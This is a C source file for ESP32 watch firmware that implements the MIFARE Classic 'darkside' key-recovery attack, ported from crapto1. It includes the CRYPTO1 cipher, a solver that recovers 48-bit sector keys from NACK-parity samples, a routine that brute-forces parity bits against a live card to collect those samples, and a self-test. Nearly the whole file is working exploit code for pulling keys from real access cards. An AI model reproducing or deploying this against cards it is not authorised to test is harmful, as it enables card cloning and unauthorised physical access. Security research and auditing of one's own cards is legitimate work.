/*
 * NocSif darkside card-only key recovery solver.
 *
 * Port of the "common prefix" NACK-parity attack from crapto1 (Copyright
 * 2008-2014 bla <blapost@gmail.com>, GPL-2.0+), adapted for the watch:
 *   - bounded PSRAM allocations (no unbounded realloc)
 *   - progress callback for UI feedback
 *   - software verification of candidate keys
 *
 * The solver takes NACK samples collected by the RF layer (nfc.cpp) and
 * recovers a 48-bit CRYPTO1 key via lfsr_common_prefix: O(2^21) filter
 * evaluations per half-state, then parity-pruned pairing.  Sub-second on
 * ESP32-S3 at 240 MHz.
 *
 * References:
 *   crapto1 (bla):       lfsr_common_prefix, lfsr_prefix_ks, check_pfx_parity
 *   Proxmark3 Iceman:    ReaderMifare, mf_dark_side, nonce2key
 *   Courtois 2009:       "The dark side of security by obscurity"
 */

#include "nfc_darkside.h"
#include <stdlib.h>
#include <string.h>

#ifndef MFKEY_HOST_TEST
#include "esp_heap_caps.h"
#include "esp_log.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_random.h"
static const char *TAG = "darkside";
#define DS_ALLOC(sz) heap_caps_malloc((sz), MALLOC_CAP_SPIRAM)
#define DS_FREE(p)   free(p)
#define DS_RAND()    esp_random()
/* The whole solve runs flat-out on the NFC worker (prio 3, pinned to CPU1). The ~105 s search would
 * otherwise never block, starving the CPU1 idle task → the idle-task watchdog (8 s) panics + reboots.
 * Yield on a WALL-CLOCK cadence, not an iteration count: per-call cost in the inner loops is high and
 * variable, so a fixed count between yields can still exceed 8 s. xTaskGetTickCount() advances from the
 * systick ISR even while this task hogs CPU1, so a 100 ms tick gate guarantees IDLE1 runs (and feeds
 * its WDT) regardless of per-iteration cost. DS_YIELD_INIT() declares the last-yield tick at the top of
 * a hot loop; DS_YIELD_TICK() blocks one 1 ms tick once ≥100 ms have elapsed. All callers (self-test +
 * the card-present attack in nfc.cpp) run on this worker task, so delaying here is legal; ~1000 yields
 * over the ~105 s run ≈ 1 s overhead. */
#define DS_YIELD_INIT()  TickType_t _ds_last = xTaskGetTickCount()
#define DS_YIELD_TICK()  do { if ((xTaskGetTickCount() - _ds_last) >= pdMS_TO_TICKS(100)) { \
                                  vTaskDelay(1); _ds_last = xTaskGetTickCount(); } } while (0)
#else
#include <stdio.h>
#define DS_ALLOC(sz) malloc(sz)
#define DS_FREE(p)   free(p)
#define DS_RAND()    ((uint32_t)rand())
#define ESP_LOGW(tag, fmt, ...) printf(fmt "\n", ##__VA_ARGS__)
#define ESP_LOGI(tag, fmt, ...) printf(fmt "\n", ##__VA_ARGS__)
#define DS_YIELD_INIT()  ((void)0)
#define DS_YIELD_TICK()  ((void)0)
#endif

/* ---------- CRYPTO1 primitives (identical to vendored crapto1) ---------- */

#define LF_POLY_ODD  (0x29CE5Cu)
#define LF_POLY_EVEN (0x870804u)
#undef BIT                         /* ESP-IDF esp_bit_defs.h (via freertos) has a 1-arg BIT; use crapto1's 2-arg one */
#define BIT(x, n)    (((x) >> (n)) & 1u)
#define BEBIT(x, n)  BIT(x, (n) ^ 24)

typedef struct { uint32_t odd, even; } ds_state_t;

static inline int ds_filter(uint32_t x) {
    uint32_t f;
    f  = 0xf22c0u >> (x       & 0xf) & 16u;
    f |= 0x6c9c0u >> (x >>  4 & 0xf) &  8u;
    f |= 0x3c8b0u >> (x >>  8 & 0xf) &  4u;
    f |= 0x1e458u >> (x >> 12 & 0xf) &  2u;
    f |= 0x0d938u >> (x >> 16 & 0xf) &  1u;
    return (int)(0xEC57E80Au >> f & 1u);
}

static inline uint8_t ds_parity32(uint32_t x) {
    return (uint8_t)__builtin_parity(x);
}

static void ds_init(ds_state_t *s, uint64_t key) {
    s->odd = s->even = 0;
    for (int i = 47; i > 0; i -= 2) {
        s->odd  = s->odd  << 1 | (uint32_t)BIT(key, (i - 1) ^ 7);
        s->even = s->even << 1 | (uint32_t)BIT(key, i ^ 7);
    }
}

static void ds_get_lfsr(const ds_state_t *s, uint64_t *out) {
    uint64_t v = 0;
    for (int i = 23; i >= 0; --i) {
        v = v << 1 | (uint64_t)BIT(s->odd,  i ^ 3);
        v = v << 1 | (uint64_t)BIT(s->even, i ^ 3);
    }
    *out = v;
}

static uint8_t ds_bit(ds_state_t *s, uint8_t in, int enc) {
    uint32_t feedin;
    uint8_t ret = (uint8_t)ds_filter(s->odd);
    feedin  = (uint32_t)(ret & !!enc);
    feedin ^= (uint32_t)!!in;
    feedin ^= LF_POLY_ODD  & s->odd;
    feedin ^= LF_POLY_EVEN & s->even;
    s->even = s->even << 1 | (uint32_t)ds_parity32(feedin);
    { uint32_t t = s->odd; s->odd = s->even; s->even = t; }
    return ret;
}

static uint32_t ds_word(ds_state_t *s, uint32_t in, int enc) {
    uint32_t ret = 0;
    for (uint32_t i = 0; i < 32; ++i)
        ret |= (uint32_t)ds_bit(s, (uint8_t)BEBIT(in, i), enc) << (i ^ 24);
    return ret;
}

static uint8_t ds_rb_bit(ds_state_t *s, uint32_t in, int fb) {
    int out; uint8_t ret;
    s->odd &= 0xffffffu;
    { uint32_t t = s->odd; s->odd = s->even; s->even = t; }
    out  = (int)(s->even & 1);
    out ^= (int)(LF_POLY_EVEN & (s->even >>= 1));
    out ^= (int)(LF_POLY_ODD & s->odd);
    out ^= (int)!!in;
    out ^= (ret = (uint8_t)ds_filter(s->odd)) & !!fb;
    s->even |= (uint32_t)ds_parity32((uint32_t)out) << 23;
    return ret;
}

static uint32_t ds_rb_word(ds_state_t *s, uint32_t in, int fb) {
    uint32_t ret = 0;
    for (int i = 31; i >= 0; --i)
        ret |= (uint32_t)ds_rb_bit(s, (uint32_t)BEBIT(in, i), fb) << (i ^ 24);
    return ret;
}

/* ---------- fastfwd table (from crapto1.c) ----------
 * Pre-computed XOR masks mapping variant c's LFSR half-state at the NACK
 * position back to variant 0's state.
 *   [0] = even half,  [1] = odd half.
 */
static const uint32_t s_ff[2][8] = {
    { 0, 0x4BC53, 0xECB1, 0x450E2, 0x25E29, 0x6E27A, 0x2B298, 0x60ECB },
    { 0, 0x1D962, 0x4BC53, 0x56531, 0xECB1, 0x135D3, 0x450E2, 0x58980 }
};

/* ---------- allocation caps ---------- */
#define DS_PREFIX_CAP  8192
#define DS_STATE_CAP   32768

/* ---------- ds_prefix_ks  (port of crapto1 lfsr_prefix_ks) ----------
 * Enumerate 2^21 candidate 21-bit partial half-states, pruning by filter
 * output against the NACK keystream for all 8 variants via the fastfwd
 * table.  Returns count in *out_n; caller frees the list.
 */
static uint32_t *ds_prefix_ks(const uint8_t ks[8], int isodd, int *out_n) {
    uint32_t *c_ = (uint32_t *)DS_ALLOC((size_t)DS_PREFIX_CAP * sizeof(uint32_t));
    if (!c_) { *out_n = 0; return NULL; }
    int n = 0;
    DS_YIELD_INIT();
    for (uint32_t i = 0; i < (1u << 21); ++i) {
        DS_YIELD_TICK();   /* 100 ms wall-clock gate — uniform with ds_common_prefix (WDT is 8 s) */
        int good = 1;
        for (uint32_t v = 0; good && v < 8; ++v) {
            uint32_t e = i ^ s_ff[isodd][v];
            good &= (BIT(ks[v], isodd)     == (uint32_t)ds_filter(e >> 1));
            good &= (BIT(ks[v], isodd + 2) == (uint32_t)ds_filter(e));
        }
        if (good) {
            if (n >= DS_PREFIX_CAP) break;
            c_[n++] = i;
        }
    }
    *out_n = n;
    return c_;
}

/* ---------- ds_check_pfx  (port of crapto1 check_pfx_parity) ----------
 * For one (odd,even) candidate: apply fastfwd for each variant, roll back
 * the LFSR through NACK + ar + nr, check 5 parity constraints per variant.
 * On pass, store the state (at position 0, after uid^nt) and return sl+1.
 */
static ds_state_t *ds_check_pfx(uint32_t pfx, uint32_t rr,
                                 const uint8_t par[8][8],
                                 uint32_t odd, uint32_t even,
                                 ds_state_t *sl, int no_par) {
    uint32_t good = 1;
    for (uint32_t c = 0; good && c < 8; ++c) {
        sl->odd  = odd  ^ s_ff[1][c];
        sl->even = even ^ s_ff[0][c];

        ds_rb_bit(sl, 0, 0);
        ds_rb_bit(sl, 0, 0);
        uint32_t ks3 = (uint32_t)ds_rb_bit(sl, 0, 0);
        uint32_t ks2 = ds_rb_word(sl, 0, 0);
        uint32_t ks1 = ds_rb_word(sl, pfx | (c << 5), 1);

        if (no_par) break;

        uint32_t nr = ks1 ^ (pfx | (c << 5));
        uint32_t rd = ks2 ^ rr;

        good &= ds_parity32(nr & 0x000000ffu) ^ par[c][3] ^ BIT(ks2, 24);
        good &= ds_parity32(rd & 0xff000000u) ^ par[c][4] ^ BIT(ks2, 16);
        good &= ds_parity32(rd & 0x00ff0000u) ^ par[c][5] ^ BIT(ks2,  8);
        good &= ds_parity32(rd & 0x0000ff00u) ^ par[c][6] ^ BIT(ks2,  0);
        good &= ds_parity32(rd & 0x000000ffu) ^ par[c][7] ^ ks3;
    }
    return sl + good;
}

/* ---------- ds_common_prefix  (port of crapto1 lfsr_common_prefix) ------
 * Pair odd and even candidate lists, extend partial states from 21 to 24
 * bits, prune via parity.  Returns candidate states (at position 0) and
 * count in *out_n.  Caller frees.
 */
static ds_state_t *ds_common_prefix(uint32_t pfx, uint32_t rr,
                                     const uint8_t ks[8],
                                     const uint8_t par[8][8],
                                     int no_par, int *out_n) {
    int n_odd = 0, n_even = 0;
    uint32_t *odd  = ds_prefix_ks(ks, 1, &n_odd);
    uint32_t *even = ds_prefix_ks(ks, 0, &n_even);

    ds_state_t *st = (ds_state_t *)DS_ALLOC((size_t)DS_STATE_CAP * sizeof(ds_state_t));
    if (!st || !odd || !even) {
        DS_FREE(st); DS_FREE(odd); DS_FREE(even);
        *out_n = 0;
        return NULL;
    }

    ds_state_t *s = st;
    int cap = DS_STATE_CAP - 1;

    /* Yield on a WALL-CLOCK gate checked once per ei-step (64 ds_check_pfx each). A single oi iteration
     * is n_even*64 ds_check_pfx calls — already > 8 s when n_even is large — so an oi-gated or any
     * fixed-count yield can starve IDLE1 mid-step (crash backtrace landed here twice). The tick gate
     * fires every ~100 ms regardless of per-call cost. */
    DS_YIELD_INIT();
    for (int oi = 0; oi < n_odd; ++oi) {
        for (int ei = 0; ei < n_even; ++ei) {
            DS_YIELD_TICK();
            for (uint32_t top = 0; top < 64; ++top) {
                odd[oi]  += 1u << 21;
                even[ei] += (uint32_t)(!(top & 7) + 1) << 21;
                if ((int)(s - st) >= cap) goto done;
                s = ds_check_pfx(pfx, rr, par, odd[oi], even[ei], s, no_par);
            }
        }
    }

done:
    *out_n = (int)(s - st);
    s->odd = s->even = 0;
    DS_FREE(odd);
    DS_FREE(even);

#ifndef MFKEY_HOST_TEST
    ESP_LOGI(TAG, "prefix_ks: %d odd, %d even -> %d states",
             n_odd, n_even, *out_n);
#endif
    return st;
}

/* ---------- software verification ----------
 * Re-run the cipher forward with a candidate key and check that the
 * predicted NACK keystream matches the observed data.
 */
static bool ds_verify_key(uint64_t key, uint32_t uid,
                           const nocsif_darkside_sample_t samp[8],
                           const uint8_t ks_expected[8]) {
    for (int c = 0; c < 8; c++) {
        if (!samp[c].received_nack) continue;

        ds_state_t v;
        ds_init(&v, key);
        ds_word(&v, uid ^ samp[c].nt, 0);    /* uid^nt  */
        ds_word(&v, samp[c].nr,       1);    /* nr (encrypted fb) */
        ds_word(&v, 0,                 0);    /* ar (autonomous) */

        uint8_t nk = 0;
        for (int b = 0; b < 4; b++)
            nk |= (uint8_t)((uint8_t)ds_bit(&v, 0, 0) << b);

        if (nk != ks_expected[c]) return false;
    }
    return true;
}

/* ======================= Public API ======================= */

nocsif_darkside_result_t nocsif_darkside_solve(
    const nocsif_darkside_collection_t *col,
    uint8_t key_out[6],
    nocsif_darkside_progress_cb progress,
    void *ctx)
{
    if (!col || !key_out || col->n_sets < 1)
        return NOCSIF_DARKSIDE_BAD_PARAM;

    /* The parity oracle constrains the LFSR only with a COMPLETE 8-variant NACK set: ds_prefix_ks
     * filters the 21-bit half-states against ks[v] for ALL 8 variants, so a missing variant (whose
     * ks[v] would be a fabricated 0) prunes the true key. A partial capture is therefore not solvable
     * here — report NO_SOLUTION so the caller re-collects, never run the filter on fabricated data. */
    /* TODO (darkside, deferred until a known-vulnerable card is on hand to validate): this solves from
     * the FIRST complete 8-variant set only. ds_verify_key already rejects a wrong candidate, so this is
     * correct, but intersecting the surviving key candidates across EVERY complete set in col would prune
     * ambiguous cases and harden against a fluke verify on a weak capture. Left single-set for now because
     * it cannot be validated without a genuinely darkside-vulnerable card. */
    int best = -1;
    for (int i = 0; i < col->n_sets; i++)
        if (col->sets[i].n_nacks >= NOCSIF_DARKSIDE_VARIANTS) { best = i; break; }
    if (best < 0) return NOCSIF_DARKSIDE_NO_SOLUTION;

    if (progress) progress(ctx, 50);

    const nocsif_darkside_sample_t *samp = col->sets[best].s;
    const uint32_t uid = col->uid;
    const uint32_t pfx = samp[0].nr & ~(7u << 5);
    const uint32_t rr  = samp[0].ar;
    const int no_par = 0;   /* full 8-NACK set guaranteed above -> all 8 keystreams present */

    /* Try both NACK plaintext values (0x05 standard, 0x04 alternate). */
    static const uint8_t nack_pt[] = { 0x05, 0x04 };

    for (int np = 0; np < 2; np++) {
        uint8_t ks[8];
        uint8_t par[8][8];

        for (int c = 0; c < 8; c++) {
            ks[c] = samp[c].received_nack ? (samp[c].ks ^ nack_pt[np]) : 0;
            for (int b = 0; b < 8; b++)
                par[c][b] = (samp[c].par >> b) & 1;
        }

        if (progress) progress(ctx, 100 + np * 400);

        int n_states = 0;
        ds_state_t *states = ds_common_prefix(pfx, rr, ks, par, no_par,
                                               &n_states);
        if (!states) return NOCSIF_DARKSIDE_NO_MEMORY;

        if (progress) progress(ctx, 400 + np * 400);

        for (int si = 0; si < n_states; si++) {
            ds_state_t st = states[si];
            ds_rb_word(&st, uid ^ samp[0].nt, 0);

            uint64_t key64;
            ds_get_lfsr(&st, &key64);

            if (ds_verify_key(key64, uid, samp, ks)) {
                for (int b = 0; b < 6; b++)
                    key_out[b] = (uint8_t)(key64 >> (40 - 8 * b));

                DS_FREE(states);
                if (progress) progress(ctx, 1000);
#ifndef MFKEY_HOST_TEST
                ESP_LOGW(TAG, "key %02X%02X%02X%02X%02X%02X "
                         "(nack=0x%02X, %d cands, set %d)",
                         key_out[0], key_out[1], key_out[2],
                         key_out[3], key_out[4], key_out[5],
                         nack_pt[np], n_states, best);
#endif
                return NOCSIF_DARKSIDE_OK;
            }
        }
        DS_FREE(states);
    }

    if (progress) progress(ctx, 1000);
#ifndef MFKEY_HOST_TEST
    ESP_LOGW(TAG, "no key verified (%d sets)", col->n_sets);
#endif
    return NOCSIF_DARKSIDE_NO_SOLUTION;
}

/* ===================== RF collection (pure state machine) ===================== *
 * Fixed-nonce darkside acquisition. For a repeatable tag nonce, the card answers an AUTH+{nr}{ar}
 * with a 4-bit encrypted NACK ONLY when all 8 transmitted parity bits decrypt correctly (else it is
 * silent). So for each of the 8 nr-variants (bits [7:5]) we search the transmitted parity until the
 * card NACKs, then record that NACK-producing parity + nibble — exactly what the solver's parity
 * oracle consumes. The RF layer is a callback, so this whole loop is host-testable against a
 * simulated card (see the host harness).
 *
 * Search cost: variant 0 brute-forces all 8 parity bits (<=256 exchanges); variants 1-7 reuse the
 * c-independent parity of the fixed nr-prefix bytes 0-2 and search only bits 3-7 (<=32 each). The
 * solver only constrains par[c][3..7], and bytes 0-2 of nr are identical across variants, so their
 * correct parity carries over. Worst case ~256 + 7*32 exchanges per set; one full set usually solves. */
#define DS_NT_PROBES      4    /* nonce-stability probes before collecting                 */
#define DS_NT_MIN_STABLE  3    /* of DS_NT_PROBES, how many must agree on one nt           */
#define DS_NT_RETRY      10    /* per-candidate re-tries when the nonce jitters            */

nocsif_darkside_result_t nocsif_darkside_collect(
    uint32_t uid, uint8_t block, uint8_t key_type,
    nocsif_darkside_send_cb send, void *ctx,
    nocsif_darkside_collection_t *col,
    nocsif_darkside_progress_cb progress, void *pctx)
{
    if (!send || !col) return NOCSIF_DARKSIDE_BAD_PARAM;

    memset(col, 0, sizeof(*col));
    col->uid = uid; col->block = block; col->key_type = key_type;

    /* --- Nonce-stability probe: fixed-nonce darkside needs a repeatable nt across power-cycles.
     * A static-nonce (magic) or a deterministic weak-PRNG card settles; a hardened card won't. --- */
    uint32_t nt0 = 0; int stable = 0; bool have = false;
    for (int p = 0; p < DS_NT_PROBES; p++) {
        uint32_t nt = 0; bool nack = false; uint8_t ks = 0;
        if (!send(ctx, 0, 0, 0, &nt, &nack, &ks)) return NOCSIF_DARKSIDE_NO_SOLUTION;  /* card lost */
        if (!have) { nt0 = nt; stable = 1; have = true; }
        else if (nt == nt0) stable++;
        else { nt0 = nt; stable = 1; }   /* re-baseline on the latest observed nonce */
    }
    if (!have || stable < DS_NT_MIN_STABLE) return NOCSIF_DARKSIDE_HARD_PRNG;
    if (progress) progress(pctx, 40);

    for (int set = 0; set < NOCSIF_DARKSIDE_MAX_SETS; set++) {
        uint32_t nr_base = DS_RAND() & ~(7u << 5);   /* bits [7:5] cleared; the variant fills them */
        uint32_t ar      = DS_RAND();
        int      n_nacks = 0;
        uint8_t  par_lo  = 0;      /* parity bits 0-2 (fixed nr-prefix) learned from variant 0       */
        bool     c0_done = false;

        for (int c = 0; c < NOCSIF_DARKSIDE_VARIANTS; c++) {
            uint32_t nr = nr_base | ((uint32_t)c << 5);
            nocsif_darkside_sample_t *s = &col->sets[set].s[c];
            s->nt = nt0; s->nr = nr; s->ar = ar; s->par = 0; s->ks = 0; s->received_nack = false;

            int  n_cand = c0_done ? 32 : 256;   /* variant 0: full 8 bits; later: only bits 3-7 */
            bool found  = false;
            for (int m = 0; m < n_cand && !found; m++) {
                uint8_t par = c0_done ? (uint8_t)((par_lo & 0x07u) | ((uint32_t)m << 3))
                                      : (uint8_t)m;
                int retry = 0;
                for (;;) {
                    uint32_t nt = 0; bool nack = false; uint8_t ks = 0;
                    if (!send(ctx, nr, ar, par, &nt, &nack, &ks)) goto set_done;   /* card lost */
                    if (nt != nt0) {                      /* nonce jittered — retry this candidate */
                        if (++retry > DS_NT_RETRY) goto set_done;   /* too unstable to pin */
                        continue;
                    }
                    if (nack) {
                        s->par = par; s->ks = (uint8_t)(ks & 0x0F); s->received_nack = true;
                        if (!c0_done) { par_lo = par; c0_done = true; }
                        n_nacks++; found = true;
                    }
                    break;
                }
            }
            /* Variant 0 brute-forces all 8 parity bits; a card with a usable parity oracle NACKs on
             * exactly one of the 256 combos. Zero NACKs over the full variant-0 sweep => no parity
             * oracle at all (weak PRNG but darkside-immune — the PM3 "unexpected behaviour" case), so
             * stop now: variants 1-7 and the remaining sets would only repeat the same empty sweep. */
            if (c == 0 && !found) goto set_done;
        }
    set_done:
        col->sets[set].n_nacks = n_nacks;
        col->n_sets = set + 1;
        if (progress) progress(pctx, 40 + (set + 1) * (950 / NOCSIF_DARKSIDE_MAX_SETS));
        if (n_nacks >= NOCSIF_DARKSIDE_VARIANTS) break;   /* a full set — enough for the parity solve */
        if (n_nacks == 0)                        break;   /* clean variant-0 sweep, no NACK -> no oracle; more sets won't differ */
    }

    if (progress) progress(pctx, 1000);

    /* A COMPLETE 8-NACK set is required for the parity-constrained solve; a partial-only capture
     * can't pin the LFSR, so it is a re-collect condition, not a solve input (see nocsif_darkside_solve). */
    for (int i = 0; i < col->n_sets; i++)
        if (col->sets[i].n_nacks >= NOCSIF_DARKSIDE_VARIANTS) return NOCSIF_DARKSIDE_OK;
    return NOCSIF_DARKSIDE_NO_SOLUTION;
}

/* ======================= Self-test ======================= */

bool nocsif_darkside_selftest(void) {
    static const uint64_t KEY    = 0xFFFFFFFFFFFFull;
    static const uint32_t UID    = 0x01020304u;
    static const uint32_t NT     = 0xCAFEBABEu;
    static const uint32_t NR_B   = 0x55AA0000u;   /* bits 5-7 of LSB = 0 */
    static const uint32_t AR     = 0x12345678u;
    static const uint8_t  NAK_PT = 0x05;

    nocsif_darkside_collection_t col;
    memset(&col, 0, sizeof(col));
    col.uid      = UID;
    col.block    = 0;
    col.key_type = 0x60;
    col.n_sets   = 1;
    col.sets[0].n_nacks = 8;

    for (int c = 0; c < 8; c++) {
        nocsif_darkside_sample_t *s = &col.sets[0].s[c];
        s->nt  = NT;
        s->nr  = NR_B | ((uint32_t)c << 5);
        s->ar  = AR;

        /* Run the cipher forward exactly as a real card would, capturing the
         * keystream the solver's NACK-parity oracle reconstructs on rollback:
         *   ks1 = keystream of the {nr} word   (encrypted feed)
         *   ks2 = keystream of the {ar} word   (feed 0, as ds_check_pfx rolls)
         *   ks3 = first NACK keystream bit      (== filter at the sample point)
         * The forward keystream equals the rolled-back keystream bit-for-bit
         * (rollback inverts the forward word), so these are the same ks1/ks2/ks3
         * ds_check_pfx sees. */
        ds_state_t v;
        ds_init(&v, KEY);
        ds_word(&v, UID ^ NT, 0);
        uint32_t ks1 = ds_word(&v, s->nr, 1);
        uint32_t ks2 = ds_word(&v, 0,     0);

        uint8_t nk = 0, ks3 = 0;
        for (int b = 0; b < 4; b++) {
            uint8_t kb = (uint8_t)ds_bit(&v, 0, 0);
            if (b == 0) ks3 = kb;
            nk |= (uint8_t)(kb << b);
        }
        s->ks            = nk ^ NAK_PT;
        s->received_nack = true;

        /* The NACK path only happens when the reader's sent parity bits match
         * the card's encrypted-parity expectation, so a valid darkside capture
         * MUST carry those parity bits.  Bake par[c][3..7] to the values that
         * satisfy ds_check_pfx's five constraints for the true key (each
         * `good &=` term resolves to 1); leaving them 0 makes the oracle reject
         * the true state and the solve returns NO_SOLUTION. */
        uint32_t nr = ks1 ^ s->nr;   /* encrypted nr (ds_check_pfx: ks1 ^ (pfx|c<<5)) */
        uint32_t rd = ks2 ^ AR;      /* ks2 ^ rr, with rr = s[0].ar == AR             */
        uint8_t par = 0;
        par |= (uint8_t)((ds_parity32(nr & 0x000000ffu) ^ BIT(ks2, 24) ^ 1u) & 1u) << 3;
        par |= (uint8_t)((ds_parity32(rd & 0xff000000u) ^ BIT(ks2, 16) ^ 1u) & 1u) << 4;
        par |= (uint8_t)((ds_parity32(rd & 0x00ff0000u) ^ BIT(ks2,  8) ^ 1u) & 1u) << 5;
        par |= (uint8_t)((ds_parity32(rd & 0x0000ff00u) ^ BIT(ks2,  0) ^ 1u) & 1u) << 6;
        par |= (uint8_t)((ds_parity32(rd & 0x000000ffu) ^ ks3          ^ 1u) & 1u) << 7;
        s->par = par;
    }

    uint8_t key_out[6];
    nocsif_darkside_result_t rc = nocsif_darkside_solve(&col, key_out,
                                                         NULL, NULL);
    bool pass = (rc == NOCSIF_DARKSIDE_OK);
    if (pass) {
        uint64_t rec = 0;
        for (int b = 0; b < 6; b++) rec = (rec << 8) | key_out[b];
        pass = (rec == KEY);
    }

#ifndef MFKEY_HOST_TEST
    ESP_LOGW(TAG, "selftest: %s", pass ? "PASS" : "FAIL");
#else
    printf("darkside selftest: %s\n", pass ? "PASS" : "FAIL");
#endif
    return pass;
}
